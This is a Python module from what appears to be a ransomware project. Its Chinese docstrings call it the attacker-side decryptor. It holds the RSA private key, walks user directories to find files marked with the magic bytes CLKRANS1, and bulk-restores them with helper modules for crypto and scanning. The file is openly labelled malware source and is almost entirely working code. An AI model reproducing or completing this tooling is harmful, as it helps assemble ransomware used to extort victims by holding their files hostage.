"""decryptor.py - 解密器（攻击者侧恢复工具）

持有 RSA 私钥，扫描已加密文件（魔数 CLKRANS1）并批量还原。
"""
from __future__ import annotations

import os
from typing import List, Optional, Tuple

from . import crypto_engine, scanner

# 加密后的扩展名（本实现就地覆盖，不追加扩展名，此处保留扩展名标识逻辑以便可选追加）
ENCRYPTED_EXT = ".locked"


def find_encrypted(roots: Optional[List[str]] = None) -> List[str]:
    """遍历根目录，找出所有带 CLKRANS1 魔数的已加密文件。"""
    if roots is None:
        roots = scanner._iter_user_dirs()

    hits: List[str] = []
    for root in roots:
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d.lower() not in scanner.DEFAULT_SKIP_DIRS]
            for fn in filenames:
                fp = os.path.join(dirpath, fn)
                try:
                    if crypto_engine.is_encrypted(fp):
                        hits.append(fp)
                except OSError:
                    continue
    return hits


def decrypt_many(private_pem: bytes, files: List[str]) -> dict:
    """批量解密，返回统计。"""
    ok = fail = 0
    for fp in files:
        try:
            crypto_engine.decrypt_file(fp, private_pem)
            ok += 1
        except Exception:  # noqa: BLE001
            fail += 1
    return {"total": len(files), "decrypted": ok, "failed": fail}


def run_full_decrypt(private_pem: bytes, roots: Optional[List[str]] = None) -> dict:
    """一键：扫描已加密文件 -> 解密。"""
    files = find_encrypted(roots)
    return decrypt_many(private_pem, files)
